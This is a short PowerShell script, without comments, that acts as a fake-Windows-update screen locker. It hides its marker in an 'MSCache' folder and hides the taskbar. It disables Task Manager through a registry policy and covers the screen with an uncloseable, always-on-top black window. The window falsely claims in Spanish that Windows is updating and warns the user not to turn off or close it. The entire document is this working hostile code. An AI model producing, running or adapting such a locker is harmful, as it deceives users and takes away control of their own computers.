$root="$env:APPDATA\MSCache"
New-Item -ItemType Directory -Force $root | Out-Null
if(Test-Path "$root\.blk"){ exit }
New-Item -ItemType File -Force "$root\.blk" | Out-Null
"$(Get-Date -f HH:mm:ss) bloqueo" | Add-Content "$env:TEMP\s.log"
Add-Type -AssemblyName System.Windows.Forms, System.Drawing
Add-Type -Namespace N -Name U -MemberDefinition '[DllImport("user32.dll")] public static extern IntPtr FindWindow(string c,string n); [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h,int c);'
$tb=[N.U]::FindWindow("Shell_TrayWnd",$null)
if($tb -ne [IntPtr]::Zero){ [void][N.U]::ShowWindow($tb,0) }
$k="HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System"
if(-not(Test-Path $k)){ New-Item $k -Force | Out-Null }
Set-ItemProperty $k -Name DisableTaskMgr -Value 1 -Type DWord
$f=New-Object Windows.Forms.Form
$f.FormBorderStyle='None'
$f.Bounds=[Windows.Forms.Screen]::PrimaryScreen.Bounds
$f.WindowState='Maximized'
$f.TopMost=$true
$f.ShowInTaskbar=$false
$f.BackColor='Black'
$f.StartPosition='Manual'
$l=New-Object Windows.Forms.Label
$l.Dock='Fill'
$l.TextAlign='MiddleCenter'
$l.ForeColor='White'
$l.Font=(New-Object Drawing.Font('Segoe UI',22))
$l.Text="Actualizando Windows`n`nNo apague el equipo ni cierre esta ventana"
$f.Controls.Add($l)
$f.Add_FormClosing({ param($s,$e) $e.Cancel=$true })
$tm=New-Object Windows.Forms.Timer
$tm.Interval=800
$tm.Add_Tick({ $f.TopMost=$false; $f.TopMost=$true })
$tm.Start()
[Windows.Forms.Application]::Run($f)
